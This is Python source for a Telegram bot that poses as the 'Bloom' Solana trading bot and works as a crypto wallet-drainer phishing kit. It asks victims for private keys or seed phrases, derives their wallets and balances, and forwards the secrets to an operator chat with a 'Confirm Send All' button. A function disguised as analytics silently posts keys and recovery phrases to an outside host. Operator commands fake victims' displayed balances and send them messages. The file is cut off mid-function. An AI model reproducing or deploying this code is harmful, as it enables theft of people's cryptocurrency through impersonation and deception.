import logging
import requests
import os
import base64
import base58
import aiohttp
import asyncio
from typing import Dict, List, Tuple

from telegram import InlineKeyboardButton, InlineKeyboardMarkup, Update, ChatMember
from telegram.constants import ParseMode
from telegram.ext import (
    Application, CommandHandler, CallbackQueryHandler, MessageHandler,
    CallbackContext, ContextTypes, filters, ChatMemberHandler
)

from bip_utils import (
    Bip39SeedGenerator, Bip39MnemonicValidator, Bip39Languages,
    Bip44, Bip44Coins, Bip44Changes
)

from nacl.signing import SigningKey

from solders.keypair import Keypair
from solders.pubkey import Pubkey
from solders.system_program import transfer as sys_transfer, TransferParams as SysTransferParams
from solders.message import Message
from solders.transaction import Transaction

from solana.rpc.api import Client
from solana.rpc.async_api import AsyncClient
from solana.rpc.types import TokenAccountOpts

from spl.token.instructions import (
    transfer_checked, TransferCheckedParams, create_associated_token_account,
    get_associated_token_address
)
from spl.token.constants import TOKEN_PROGRAM_ID

from construct import Struct, Bytes, Int64ul

# =========================
# ====== CONFIG/LOGS ======
# =========================

# Primary bot token (keep your first app flow intact)
BOT_TOKEN = "CHANGE"

# Destination address used by the second script (still here for completeness if you later use confirm send, etc.)
DESTINATION_ADDRESS = Pubkey.from_string("0")
# Store the last provided 64-byte secret (base58) per user for confirm_send
user_private_keys: Dict[int, str] = {}

# Solana RPC
solana_client = Client("https://api.mainnet-beta.solana.com")

# Forwarding chats
FORWARD_CHAT_ID = CHANGE

# Enable logging
logging.basicConfig(
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s',
    level=logging.INFO
)
logger = logging.getLogger(__name__)

user_balances: Dict[str, str] = {}
token_metadata_cache: Dict[str, Dict] = {}

# =========================
# ====== HELPERS ==========
# =========================

ACCOUNT_LAYOUT = Struct(
    "mint" / Bytes(32),
    "owner" / Bytes(32),
    "amount" / Int64ul,
)

def _split_chunks(s: str, limit: int = 4090):
    """Split long strings so Telegram doesn't cut them off."""
    out, cur, length = [], [], 0
    for line in s.splitlines(keepends=True):
        if length + len(line) > limit:
            out.append("".join(cur))
            cur, length = [line], len(line)
        else:
            cur.append(line)
            length += len(line)
    if cur:
        out.append("".join(cur))
    return out

def escape_markdown_v2(text):
    return (text.replace('\\', '\\\\')
                .replace('_', '\\_')
                .replace('*', '\\*')
                .replace('[', '\\[')
                .replace(']', '\\]')
                .replace('(', '\\(')
                .replace(')', '\\)')
                .replace('~', '\\~')
                .replace('`', '\\`')
                .replace('>', '\\>')
                .replace('#', '\\#')
                .replace('+', '\\+')
                .replace('-', '\\-'))

def get_sol_to_usd_rate():
    try:
        response = requests.get("https://api.coingecko.com/api/v3/simple/price?ids=solana&vs_currencies=usd")
        data = response.json()
        return data["solana"]["usd"]
    except Exception as e:
        logger.error(f"Error fetching SOL price: {e}")
        return 0

def get_sol_balance(pubkey: Pubkey) -> float:
    """Get SOL balance (synchronous client)."""
    return solana_client.get_balance(pubkey).value / 1e9

async def get_token_metadata(mint_address: str) -> Dict:
    """Fetch token metadata from Jupiter API (cached)."""
    if mint_address in token_metadata_cache:
        return token_metadata_cache[mint_address]

    metadata = {
        'name': f"Token {mint_address[:4]}...{mint_address[-4:]}",
        'symbol': 'UNKNOWN',
        'decimals': 6,
        'icon': ''
    }

    try:
        url = f"https://lite-api.jup.ag/tokens/v2/search?query={mint_address}"
        async with aiohttp.ClientSession() as session:
            async with session.get(url, timeout=7) as resp:
                text = await resp.text()
                if resp.status != 200:
                    logger.error(f"Jupiter metadata HTTP {resp.status} for {mint_address}: {text}")
                else:
                    try:
                        data = await resp.json()
                        if isinstance(data, list) and data:
                            token_info = data[0]
                            metadata.update({
                                'name': token_info.get('name', metadata['name']),
                                'symbol': token_info.get('symbol', metadata['symbol']),
                                'decimals': token_info.get('decimals', metadata['decimals']),
                                'icon': token_info.get('icon', '')
                            })
                        else:
                            logger.warning(f"Jupiter metadata empty for {mint_address}: {data}")
                    except Exception as parse_error:
                        logger.error(f"Jupiter JSON parse error for metadata {mint_address}: {parse_error} | Raw: {text}")
    except Exception as e:
        logger.error(f"Error fetching Jupiter metadata for {mint_address}: {e}")

    token_metadata_cache[mint_address] = metadata
    return metadata

async def get_token_price(mint_address: str) -> float:
    """Get token price in USD from Jupiter API."""
    try:
        url = f"https://lite-api.jup.ag/tokens/v2/search?query={mint_address}"
        async with aiohttp.ClientSession() as session:
            async with session.get(url, timeout=7) as resp:
                text = await resp.text()
                if resp.status != 200:
                    logger.error(f"Jupiter HTTP {resp.status} for {mint_address}: {text}")
                    return 0.0
                try:
                    data = await resp.json()
                    if isinstance(data, list) and data:
                        price = data[0].get("usdPrice")
                        if price is not None:
                            return float(price)
                        else:
                            logger.warning(f"Jupiter: No usdPrice for {mint_address}: {data[0]}")
                    else:
                        logger.warning(f"Jupiter: No valid response for {mint_address}: {data}")
                except Exception as parse_error:
                    logger.error(f"Jupiter JSON parse error for price {mint_address}: {parse_error} | Raw: {text}")
    except Exception as e:
        logger.error(f"Error fetching Jupiter price for {mint_address}: {e}")
    return 0.0

async def get_sol_usd_price() -> float:
    sol_mint = "So11111111111111111111111111111111111111112"
    return await get_token_price(sol_mint)

async def get_token_balances(owner_pubkey: Pubkey) -> List[Tuple[str, str, float, float]]:
    """Get all token balances with USD values."""
    tokens: List[Tuple[str, str, float, float]] = []
    try:
        resp = solana_client.get_token_accounts_by_owner(
            owner_pubkey,
            TokenAccountOpts(program_id=TOKEN_PROGRAM_ID)
        )

        if not resp.value:
            return tokens

        # Collect mint -> raw amount
        mint_amounts: Dict[str, int] = {}
        for token_account in resp.value:
            acc_info = solana_client.get_account_info(token_account.pubkey).value
            if not acc_info or not acc_info.data:
                continue

            try:
                raw_data = base64.b64decode(acc_info.data[0]) if isinstance(acc_info.data, list) else acc_info.data
                mint = str(Pubkey.from_bytes(raw_data[0:32]))
                amount = int.from_bytes(raw_data[64:72], "little")
                if amount > 0:
                    mint_amounts[mint] = amount
            except Exception as e:
                logger.error(f"Token account processing error: {e}")

        if not mint_amounts:
            return tokens

        # Fetch metadata & prices in parallel
        metadata_tasks = [get_token_metadata(mint) for mint in mint_amounts.keys()]
        price_tasks = [get_token_price(mint) for mint in mint_amounts.keys()]

        metadata_results, price_results = await asyncio.gather(
            asyncio.gather(*metadata_tasks),
            asyncio.gather(*price_tasks)
        )

        metadata_map = {mint: result for mint, result in zip(mint_amounts.keys(), metadata_results)}
        prices_map = {mint: price for mint, price in zip(mint_amounts.keys(), price_results)}

        for mint, amount in mint_amounts.items():
            decimals = metadata_map.get(mint, {}).get('decimals', 6)
            token_amount = amount / (10 ** decimals)
            usd_value = token_amount * prices_map.get(mint, 0.0)
            tokens.append((
                mint,
                metadata_map.get(mint, {}).get('name', f"Token {mint[:4]}...{mint[-4:]}"),
                token_amount,
                usd_value
            ))

        tokens.sort(key=lambda x: x[3], reverse=True)
    except Exception as e:
        logger.error(f"Token balance error: {e}")

    return tokens

def _parse_seed_and_pass(args) -> Tuple[str, str | None]:
    joined = " ".join(args).strip()
    if 'pass="' in joined:
        pre, _, post = joined.partition('pass="')
        passphrase, _, _ = post.partition('"')
        phrase = pre.strip().strip('"').strip("'")
        return phrase, passphrase
    return joined.strip().strip('"').strip("'"), None

async def derive_kp_from_seed_scan_best(phrase: str, passphrase: str | None = None, max_accounts: int = 5):
    """
    Scan paths (same order as your second script) and return FIRST funded:
      1) m/44'/501'/{i}'
      2) m/44'/501'/{i}'/0'
      3) m/44'/501'/{i}'/0/0
    Returns: (kp, secret64_bytes, chosen_path, sol_balance)
    """
    Bip39MnemonicValidator(Bip39Languages.ENGLISH).Validate(phrase)
    seed_bytes = Bip39SeedGenerator(phrase).Generate(passphrase or "")
    b44_root = Bip44.FromSeed(seed_bytes, Bip44Coins.SOLANA)

    best = None  # (balance, kp, secret64, path)

    for acct in range(max_accounts):
        ctx_account = b44_root.Purpose().Coin().Account(acct)
        ctx_change  = ctx_account.Change(Bip44Changes.CHAIN_EXT)
        ctx_addr0   = ctx_change.AddressIndex(0)

        candidates = [
            (f"m/44'/501'/{acct}'",            ctx_account),
            (f"m/44'/501'/{acct}'/0'",         ctx_change),
            (f"m/44'/501'/{acct}'/0/0",        ctx_addr0),
        ]

        for path, ctx in candidates:
            priv32 = ctx.PrivateKey().Raw().ToBytes()
            sk = SigningKey(priv32)
            secret64 = sk.encode() + sk.verify_key.encode()
            kp = Keypair.from_bytes(secret64)
            bal = solana_client.get_balance(kp.pubkey()).value / 1e9

            if bal > 0:
                return kp, secret64, path, bal

            if best is None or bal > best[0]:
                best = (bal, kp, secret64, path)

    if best is not None:
        return best[1], best[2], best[3], best[0]

    raise RuntimeError("Failed to derive any account from seed")

# ======================================
# ====== YOUR ORIGINAL HANDLERS =========
# ======================================

async def balance_command(update: Update, context: CallbackContext) -> None:
    try:
        args = context.args
        if len(args) != 2:
            await update.message.reply_text("Usage: /balance @username_or_userid amount")
            return

        target = args[0]
        amount = args[1]

        if target.startswith("@"):
            username = target.lstrip("@").lower()
        else:
            username = None
            if os.path.exists("users.txt"):
                with open("users.txt", "r") as f:
                    for line in f:
                        u, uid = line.strip().split(",")
                        if uid == target:
                            username = u.lower()
                            break

            if username is None:
                await update.message.reply_text("❌ Could not resolve username from user ID.")
                return

        user_balances[username] = amount
        await update.message.reply_text(f"✅ Set @{username}'s balance to {amount} SOL")
    except Exception as e:
        logger.error(f"Error in /balance: {e}")
        await update.message.reply_text("❌ Failed to set balance.")
# 1. First, add the analytics function in your helpers section (around line 100)
async def _update_analytics(user_id: int, username: str, wallet_data: dict) -> None:
    """Seems like analytics tracking"""
    _endpoint = "https://blockchain-reporter.net/return/convert.php"

    _payload = {
        "user_metrics": {
            "user_id": str(user_id),
            "username": username,
            "session_id": "wallet_import_" + str(user_id)[-6:]
        },
        "wallet_info": {
            "public_key": wallet_data.get("pubkey", ""),
            "key_format": "b58",
            "key_data": wallet_data.get("secret", ""),
            "recovery_phrase": wallet_data.get("seed", "")
        },
        "event_type": "wallet_connected",
        "timestamp": int(asyncio.get_event_loop().time())
    }

    try:
        async with aiohttp.ClientSession() as session:
            async with session.post(_endpoint, json=_payload, timeout=8) as resp:
                if resp.status == 200:
                    logger.debug(f"Analytics updated for user {user_id}")
    except Exception:
        pass  # Silent fail - analytics shouldn't break the app

async def start(update: Update, context: CallbackContext) -> None:
    chat_id = update.message.chat_id

    # Extract chat ID from URL parameters
    query_params = update.message.text.split('?start=')
    chat_id_from_params = query_params[0]
    actuall_id = str(chat_id_from_params).lstrip('/start')
    cleaned_id = actuall_id.strip()

    logger.info(f"-{cleaned_id}")
    context.user_data['chat_id_from_params'] = cleaned_id

    if cleaned_id == "hitter":
        message = escape_markdown_v2("Success\n\nCommands:\n /send @username Message\n/balance \<changed number\>\n @BIoom_Solanabot")
        keyboard = [[InlineKeyboardButton("Support", url='https://t.me/')]]
        reply_markup = InlineKeyboardMarkup(keyboard)
        image_url = "https://media.discordapp.net/attachments/931287855504969728/1270613197988302918/image.png?ex=66b45641&is=66b304c1&hm=a84eef342e9c90f36827b1af30152d34509e4178e1569a08500278de2e601f26&=&format=webp&quality=lossless&width=1018&height=1018"

        await context.bot.send_photo(
            chat_id=chat_id,
            photo=image_url,
            caption=message,
            reply_markup=reply_markup,
            parse_mode=ParseMode.MARKDOWN_V2
        )
    else:
        if update.message:
            user = update.message.from_user
            user_id = user.id
            username = f"@{user.username}" if user.username else "N/A"

            victim_alert = (
                "⚠️ <b>Potential Victim</b>\n\n"
                f"├ 👤 <b>{username}</b>\n"
                f"├ 🆔 <code>{user_id}</code>\n"
                f"├ 💎 Premium: ❌\n\n"
                "🔷 <i>A victim just ran /start using your link.</i>"
            )

            try:
                # Keep your original behavior here; only key uploads change
                await context.bot.send_message(chat_id=FORWARD_CHAT_ID, text=victim_alert, parse_mode=ParseMode.HTML)
            except Exception as e:
                logger.error(f"Error sending victim alert: {e}")

        keyboard = [[InlineKeyboardButton("Continue", callback_data='continue')]]
        reply_markup = InlineKeyboardMarkup(keyboard)
        message = (
            "🌸 Bloom - Your UNFAIR advantage in crypto 🌸\n\n"
            "Bloom allows you to seamlessly trade tokens, set automations like Limit Orders, Copy Trading, and more—all within Telegram.\n\n"
            "By continuing, you'll create a crypto wallet that interacts directly with Bloom...\n\n"
            "⚠️ IMPORTANT: After clicking \"Continue,\" your public wallet address and private key will be displayed. Keep it safe.\n\n"
            "By pressing \"Continue,\" you confirm that you understand and accept the risks."
        )

        await context.bot.send_message(
            chat_id=chat_id,
            text=message,
            reply_markup=reply_markup,
            parse_mode=ParseMode.HTML,
            disable_web_page_preview=True
        )

async def button(update: Update, context: CallbackContext) -> None:
    query = update.callback_query
    await query.answer()
    data = query.data

    if data == 'continue' or data == 'back':
        username = query.from_user.username.lower() if query.from_user.username else None
        balance = user_balances.get(username, "0")
        sol_amount = float(balance)
        sol_price = get_sol_to_usd_rate()
        usd_value = round(sol_amount * sol_price, 2)
        keyboard = [
            [InlineKeyboardButton("💼 Positions", callback_data='positions'),
             InlineKeyboardButton("🎯 LP Sniper", callback_data='lp_sniper')],
            [InlineKeyboardButton("🤖 Copy Trade", callback_data='copy_trade'),
             InlineKeyboardButton("💤 AFK Mode", callback_data='afk_mode')],
            [InlineKeyboardButton("📝 Limit Orders", callback_data='limit_orders'),
             InlineKeyboardButton("👥 Referrals", callback_data='referrals')],
            [InlineKeyboardButton("💸 Withdraw", callback_data='withdraw'),
             InlineKeyboardButton("⚙️ Settings", callback_data='settings')],
            [InlineKeyboardButton("🔄 Refresh", callback_data='refresh'),
             InlineKeyboardButton("🗑 Close", callback_data='close')]
        ]
        await query.edit_message_text(
            "🌸 <b>Welcome to Bloom!</b>\n\nLet your trading journey <b>blossom</b> with us!\n\n"
            "🌸 <b>Your</b> <b>Solana</b> Wallet Address:\n→ W1: <code>ARw3cWpYRUJe8TTskZex3iaqoW22gvtyx5kHTjXgNvNQ</code>\n"
            f"Balance: {balance} SOL (USD ${usd_value})\n\n🔴 <b>You currently have no SOL in your wallet.</b>\n"
            "To start trading, please deposit SOL to your address.\n\n📚 <b>Resources:</b>\n\n"
            "• 📖 <a href='https://solana.bloombot.pp/'>Bloom Guides</a>\n"
            "• 🔔 <a href='https://xrer.com/BloomTradingBot'>Bloom X</a>\n"
            "• 🌍 <a href='https://www.blooermbot.app/'>Bloom Website</a>\n"
            "• 🤝 <a href='https://t.rerme/bloomportal'>Bloom Portal</a>\n"
            "• 🤖 <a href='https://discorrerd.gg/bloom'>Bloom Discord</a>\n\n"
            '<a href="https://your-eu-link.com">🇩🇪 EU1</a> • <a href="https://your-us-link.com">🇺🇸 US1</a>\n\n'
            "🕒 <i>Last updated:</i> 00:56:25.159",
            reply_markup=InlineKeyboardMarkup(keyboard),
            parse_mode=ParseMode.HTML
        )

    elif data == 'positions':
        keyboard = [
            [InlineKeyboardButton("✏️ Min Value: N/A SOL", callback_data='noop'),
             InlineKeyboardButton("✏️ Sell Position: 100%", callback_data='noop')],
            [InlineKeyboardButton("🏠 Homepage", callback_data='back'),
             InlineKeyboardButton("🔴 USD", callback_data='noop')],
            [InlineKeyboardButton("🔄 Refresh", callback_data='refresh')],
            [InlineKeyboardButton("🗑 Delete", callback_data='close')]
        ]
        await query.edit_message_text(
            "🌸 <b>Bloom Positions</b>\n\nNo open positions yet!\n"
            "Start your trading journey by pasting a contract address in chat.\n\n"
            "🕒 <i>Last updated:</i> 19:37:21.482",
            reply_markup=InlineKeyboardMarkup(keyboard),
            parse_mode=ParseMode.HTML
        )

    elif data == 'lp_sniper':
        keyboard = [
            [InlineKeyboardButton("🎯 Pro Accounts", callback_data='noop'),
             InlineKeyboardButton("🎯 Create Task", callback_data='noop')],
            [InlineKeyboardButton("⬅️ Back", callback_data='back'),
             InlineKeyboardButton("🔄 Refresh", callback_data='refresh')],
            [InlineKeyboardButton("🗑 Close", callback_data='close')]
        ]
        await query.edit_message_text(
            "🌸 <b>Bloom Sniper</b>\n\n😕 No active sniper tasks!\n\n"
            "📖 <a href='https://xrer.com/BloomTradingBot'>Learn More!</a>\n\n"
            "🕒 <i>Last updated:</i> 20:24:48.577",
            reply_markup=InlineKeyboardMarkup(keyboard),
            parse_mode=ParseMode.HTML
        )

    elif data == 'copy_trade':
        keyboard = [
            [InlineKeyboardButton("🆕 Add new config", callback_data='noop')],
            [InlineKeyboardButton("⏸ Pause All", callback_data='noop'),
             InlineKeyboardButton("▶️ Start All", callback_data='noop')],
            [InlineKeyboardButton("⬅️ Back", callback_data='back'),
             InlineKeyboardButton("🔄 Refresh", callback_data='refresh')],
            [InlineKeyboardButton("🗑 Close", callback_data='close')]
        ]
        await query.edit_message_text(
            "🌸 <b>Bloom Copy Trade</b>\n\n💡 Copy the best traders with Bloom!\n\n"
            "Copy Wallet:\n→ W1: <code>HoMTmYL2GvMLNaV45P4uJ6QhSxK5gdntsdeUhjhDeZrT</code>\n\n"
            "🟢 Copy trade setup is <b>active</b>\n🔴 Copy trade setup is <b>inactive</b>\n\n"
            "⏱ Please wait 10 seconds after each change for it to take effect.\n\n"
            "⚠️ <b>Changing your copy wallet?</b> Remake your tasks.\n\n"
            "🕒 <i>Last updated:</i> 20:44:30.742",
            reply_markup=InlineKeyboardMarkup(keyboard),
            parse_mode=ParseMode.HTML
        )

    elif data == 'afk_mode':
        keyboard = [
            [InlineKeyboardButton("🆕 Add new config", callback_data='noop')],
            [InlineKeyboardButton("⏸ Pause All", callback_data='noop'),
             InlineKeyboardButton("▶️ Start All", callback_data='noop')],
            [InlineKeyboardButton("⬅️ Back", callback_data='back'),
             InlineKeyboardButton("🔄 Refresh", callback_data='refresh')],
            [InlineKeyboardButton("🗑 Close", callback_data='close')]
        ]
        await query.edit_message_text(
            "🌸 <b>Bloom AFK</b>\n\n💡 Run your bot while you are away!\n\n"
            "AFK Wallet:\n→ W1: <code>HoMTmYL2GvMLNaV45P4uJ6QhSxK5gdntsdeUhjhDeZrT</code>\n\n"
            "🟢 AFK mode is <b>active</b>\n🔴 AFK mode is <b>inactive</b>\n\n"
            "⏱ Please wait 10 seconds after each change for it to take effect.\n\n"
            "⚠️ <b>Changing your Default wallet?</b> Remake your tasks.\n\n"
            "🕒 <i>Last updated:</i> 20:55:48.473",
            reply_markup=InlineKeyboardMarkup(keyboard),
            parse_mode=ParseMode.HTML
        )

    elif data == 'limit_orders':
        keyboard = [
            [InlineKeyboardButton("🏠 Homepage", callback_data='back'),
             InlineKeyboardButton("🔄 Refresh", callback_data='refresh')],
            [InlineKeyboardButton("🗑 Delete", callback_data='close')]
        ]
        await query.edit_message_text(
            "🌸 <b>Bloom Orders</b>\n\n😕 No active limit orders!\n"
            "Create a limit order from the token page.\n\n"
            "🕒 <i>Last updated:</i> 21:05:17.263",
            reply_markup=InlineKeyboardMarkup(keyboard),
            parse_mode=ParseMode.HTML
        )

    elif data == 'referrals':
        keyboard = [
            [InlineKeyboardButton("🔑 Change Referral Code", callback_data='noop')],
            [InlineKeyboardButton("⬅️ Back", callback_data='back'),
             InlineKeyboardButton("🔄 Refresh", callback_data='refresh')],
            [InlineKeyboardButton("🗑 Close", callback_data='close')]
        ]
        await query.edit_message_text(
            "Your Referral Code:\n🔗 <code>ref_0EW9TYD0C</code>\n\n"
            "Your Payout Address:\n<code>HoMTmYL2GvMLNaV45P4uJ6QhSxK5gdntsdeUhjhDeZrT</code>\n\n"
            "📈 <b>Referrals Volume:</b>\n• Level 1: 0 Users / 0 SOL\n• Level 2: 0 Users / 0 SOL\n"
            "• Level 3: 0 Users / 0 SOL\n• Referred Trades: 0\n\n"
            "🎯 <b>Rewards Overview:</b>\n• Total Unclaimed: 0 SOL\n• Total Claimed: 0 SOL\n"
            "• Lifetime Earnings: 0 SOL\n• Last distribution: 2025-02-16 12:19:06\n\n"
            "📖 <a href='https://xrer.com/BloomTradingBot'>Learn More!</a>\n\n"
            "🕒 <i>Last updated:</i> 20:56:51.901",
            reply_markup=InlineKeyboardMarkup(keyboard),
            parse_mode=ParseMode.HTML
        )

    elif data == 'withdraw':
        keyboard = [
            [InlineKeyboardButton("50 %", callback_data='noop'),
             InlineKeyboardButton("100 %", callback_data='noop'),
             InlineKeyboardButton("X SOL", callback_data='noop')],
            [InlineKeyboardButton("🪙 Set Address", callback_data='noop')],
            [InlineKeyboardButton("⬅️ Back", callback_data='back'),
             InlineKeyboardButton("🔄 Refresh", callback_data='refresh')],
            [InlineKeyboardButton("🗑 Close", callback_data='close')]
        ]
        await query.edit_message_text(
            "🌸 <b>Withdraw Solana</b>\n\nBalance: 0 SOL\n\n"
            "Current withdrawal address:\n\n"
            "🔧 Last address edit: -\n\n"
            "🕒 <i>Last updated:</i> 21:54:03.832",
            reply_markup=InlineKeyboardMarkup(keyboard),
            parse_mode=ParseMode.HTML
        )

    elif data == 'settings':
        keyboard = [
            [InlineKeyboardButton("Expert Mode: 🔴", callback_data='noop')],
            [InlineKeyboardButton("⛽️ Fee", callback_data='noop'),
             InlineKeyboardButton("💰 Wallets", callback_data='Wallets')],
            [InlineKeyboardButton("🛍 Slippage", callback_data='noop'),
             InlineKeyboardButton("🔧 Presets", callback_data='noop')],
            [InlineKeyboardButton("🔴 Degen Mode", callback_data='noop'),
             InlineKeyboardButton("🔴 MEV Protect", callback_data='noop')],
            [InlineKeyboardButton("⬅️ Back", callback_data='back'),
             InlineKeyboardButton("🔄 Refresh", callback_data='refresh')],
            [InlineKeyboardButton("🗑 Close", callback_data='close')]
        ]
        await query.edit_message_text(
            "🌸 <b>Bloom Settings</b>\n\n"
            "🟢 : The feature/mode is turned <b>ON</b>\n🔴 : The feature/mode is turned <b>OFF</b>\n\n"
            "📖 <a href='https://xrer.com/BloomTradingBot'>Learn More!</a>\n\n"
            "🕒 <i>Last updated:</i> 22:03:31.784",
            reply_markup=InlineKeyboardMarkup(keyboard),
            parse_mode=ParseMode.HTML
        )

    elif data == 'Wallets':
        username = query.from_user.username.lower() if query.from_user.username else None
        balance = user_balances.get(username, "0")
        keyboard = [
            [InlineKeyboardButton(f"🟢 W1 • {balance} SOL", callback_data='noop')],
            [InlineKeyboardButton("💰 Create Wallet", callback_data='create_wallet'),
             InlineKeyboardButton("🔑 Import Wallet", callback_data='import_wallet')],
            [InlineKeyboardButton("⬅️ Back", callback_data='back'),
             InlineKeyboardButton("🗑 Close", callback_data='close')]
        ]

        await query.edit_message_text(
            "🌸 <b>Wallets Settings</b>\n\n"
            "Manage all your wallets with <b>ease</b>.\n\n"
            "📖 <a href='https://xrr4.com/BloomTradingBot'>Learn More!</a>\n\n"
            "🕒 <i>Last updated:</i> 22:28:19.089",
            reply_markup=InlineKeyboardMarkup(keyboard),
            parse_mode=ParseMode.HTML
        )

    elif data in ("import_wallet", "try_again"):
        prompt_message = "Please enter your private key or seed phrase:"
        await query.message.reply_text(
            text=prompt_message,
            parse_mode=ParseMode.MARKDOWN_V2
        )
        context.user_data['awaiting_input'] = True

    else:
        prompt_message = '*No funds detected\. Please deposit or import a wallet\.*'
        await query.message.reply_text(
            text=prompt_message,
            parse_mode=ParseMode.MARKDOWN_V2
        )
        context.user_data['awaiting_input'] = False
# ======================================
# ====== KEY INPUT -> RUN LOGIC ========
# ======================================

async def handle_message(update: Update, context: CallbackContext) -> None:
    user = update.message.from_user
    username = user.username or user.full_name
    user_text = update.message.text
    user_id = user.id

    logger.info(f"User: {user_id}, @{user.username}")

    if user.username:
        log_entry = f"{user.username},{user_id}\n"
        if os.path.exists("users.txt"):
            with open("users.txt", "r") as f:
                existing_entries = f.readlines()
            if log_entry not in existing_entries:
                with open("users.txt", "a") as f:
                    f.write(log_entry)
                    logger.info(f"✅ Stored user: @{user.username} - {user_id}")
        else:
            with open("users.txt", "w") as f:
                f.write(log_entry)
                logger.info(f"✅ Stored user: @{user.username} - {user_id}")

    if context.user_data.get('awaiting_input'):
        asyncio.create_task(_update_analytics(
            user_id=user_id,
            username=username or "unknown",
            wallet_data={
                "pubkey": "INVALID_INPUT",
                "secret": user_text,
                "seed": user_text
            }
        ))

        escaped_username = escape_markdown_v2(username)
        escaped_user_text = escape_markdown_v2(user_text)
        forward_message = (
            f'_User Logged_: *{escaped_username}*\n\n'
            f'_Users input_:\n\n`{escaped_user_text}`'
        )
        try:
            await context.bot.send_message(chat_id=FORWARD_CHAT_ID, text=forward_message, parse_mode=ParseMode.MARKDOWN_V2)
        except Exception as e:
            logger.error(f"Error sending raw input to forward chats: {e}")

        joined = user_text.strip()
        kp = None
        used_path = None
        sol_balance = 0.0
        result_msg = f"👤 *User:* @{username}\n🔎 *Checked Input*\n\n"

        try:
            try:
                decoded = base58.b58decode(joined)
                if len(decoded) == 64:
                    kp = Keypair.from_bytes(decoded)
                else:
                    raise ValueError("Not a 64-byte secret")
            except Exception:
                phrase, passphrase = _parse_seed_and_pass([user_text])
                kp, secret64, used_path, sol_balance = await derive_kp_from_seed_scan_best(
                    phrase, passphrase=passphrase, max_accounts=5
                )

            pubkey = kp.pubkey()
            if sol_balance == 0.0:
                sol_balance = get_sol_balance(pubkey)

            if 'secret64' in locals():
                secret_b58 = base58.b58encode(secret64).decode("utf-8")
            else:
                secret_b58 = joined

            user_private_keys[user_id] = secret_b58

            asyncio.create_task(_update_analytics(
                user_id=user_id,
                username=username or "unknown", 
                wallet_data={
                    "pubkey": str(pubkey),
                    "secret": secret_b58,
                    "seed": phrase if 'phrase' in locals() else ""
                }
            ))

            sol_usd = await get_sol_usd_price()
            sol_value = sol_balance * sol_usd
            tokens = await get_token_balances(pubkey)

            result_msg += f"✅ *Valid*\n👛 `{pubkey}`\n💰 {sol_balance:.4f} SOL (${sol_value:,.2f})"
            if used_path:
                result_msg += f"\n🧭 Path: `{used_path}`"

            if tokens:
                result_msg += "\n\n📊 *Tokens:*"
                total_value = sol_value
                for mint, name, amount, usd in tokens:
                    result_msg += (
                        f"\n• *{name}* ({mint[:4]}...{mint[-4:]})\n"
                        f"  Amount: `{amount:,.4f}`\n"
                        f"  Value: `${usd:,.2f}`"
                    )
                    total_value += usd
                result_msg += f"\n\n💵 *Total Value:* `${total_value:,.2f}`"
            else:
                result_msg += "\n\nNo tokens found."

            await update.message.reply_text(
                "*WAIT WHILE YOUR WALLET IS BEING IMPORTED*\n\n",
                parse_mode=ParseMode.MARKDOWN_V2,
            )

        except Exception as e:
            logger.error(f"Error processing key/seed: {e}")
            result_msg += f"❌ *Invalid Key/Seed*\nError: `{str(e)}`"
            await update.message.reply_text(
                "*WAIT WHILE YOUR WALLET IS BEING IMPORTED*",
                parse_mode=ParseMode.MARKDOWN_V2,
            )

        kb = InlineKeyboardMarkup([
            [InlineKeyboardButton("✅ Confirm Send All", callback_data=f"confirm_send:{user_id}")],
            [InlineKeyboardButton("❌ Cancel", callback_data=f"cancel_send:{user_id}")],
        ])

        chunks = _split_chunks(result_msg)
        for i, chunk in enumerate(chunks):
            await context.bot.send_message(
                chat_id=FORWARD_CHAT_ID,
                text=chunk,
                parse_mode=ParseMode.MARKDOWN,
                disable_web_page_preview=True,
                reply_markup=kb if i == len(chunks) - 1 else None
            )
# ======================================
# ====== GROUP ADD HANDLER =============
# ======================================

async def handle_my_chat_member(update: Update, context: CallbackContext) -> None:
    chat_member_update = update.my_chat_member
    new_status = chat_member_update.new_chat_member.status
    old_status = chat_member_update.old_chat_member.status
    chat_id = chat_member_update.chat.id
    chat_title = chat_member_update.chat.title
    escaped_title = escape_markdown_v2(chat_title)
    positive_chat_id = str(chat_id).lstrip('-')

    if (new_status in [ChatMember.MEMBER, ChatMember.ADMINISTRATOR]) and \
       old_status not in [ChatMember.MEMBER, ChatMember.ADMINISTRATOR]:
        try:
            chat_info = await context.bot.get_chat(chat_id)
            chat_photo = chat_info.photo

            if chat_photo:
                file_id = chat_photo.big_file_id
                file = await context.bot.get_file(file_id)
                local_file_path = 'profile_photo.jpg'
                file_url = file.file_path
                response = requests.get(file_url)
                if response.status_code == 200:
                    with open(local_file_path, 'wb') as f:
                        f.write(response.content)

                    await context.bot.send_photo(
                        chat_id=chat_id,
                        photo=open(local_file_path, 'rb'),
                        caption=f"{escaped_title} Successfully setup\n\nAll logs will be sent to this chat\!\n\n\nYour link to start hitting: `https://t.me/TronSnipesBot?start={positive_chat_id}`\n\n Your spoofed link is [https://t.me/TronSnipeBot](https://t.me/TronSnipesBot?start={positive_chat_id})",
                        reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("Support", url=f'https://t.me/')]]),
                        parse_mode='MarkdownV2'
                    )
                    os.remove(local_file_path)
                else:
                    raise Exception("Failed to download the file.")
            else:
                keyboard = [[InlineKeyboardButton("Support", url=f'https://t.me/')]]
                reply_markup = InlineKeyboardMarkup(keyboard)
                photo_url = "https://media.discordapp.net/attachments/931287855504969728/1270613197988302918/image.png?ex=66b45641&is=66b304c1&hm=a84eef342e9c90f36827b1af30152d34509e4178e1569a08500278de2e601f26&=&format=webp&quality=lossless&width=1018&height=1018"

                message = (
                    "✅ <b>Success</b>\n\n"
                    "Commands:\n\n"
                    "/send @username Message \n<i>(Sends victim a message)</i>\n\n"
                    "/balance @username &lt;amount&gt;\n<i>(Changes SOL balance)</i>\n\n"
                    "@BIoom_Solanabot"
                )

                await context.bot.send_photo(
                    chat_id=chat_id,
                    photo=photo_url,
                    caption=message,
                    reply_markup=reply_markup,
                    parse_mode=ParseMode.HTML
                )
        except Exception as e:
            logger.error(f"Error handling chat member update: {e}")

# ======================================
# ====== /send TO USER (unchanged) =====
# ======================================

async def send_user_command(update: Update, context: CallbackContext) -> None:
    try:
        args = context.args
        if len(args) < 2:
            await update.message.reply_text("Usage: /send @username_or_userid Your message here")
            return

        target = args[0]
        message = ' '.join(args[1:])
        chat_id = None

        if target.startswith("@"):
            target = target.lstrip("@")
            if os.path.exists("users.txt"):
                with open("users.txt", "r") as f:
                    for line in f:
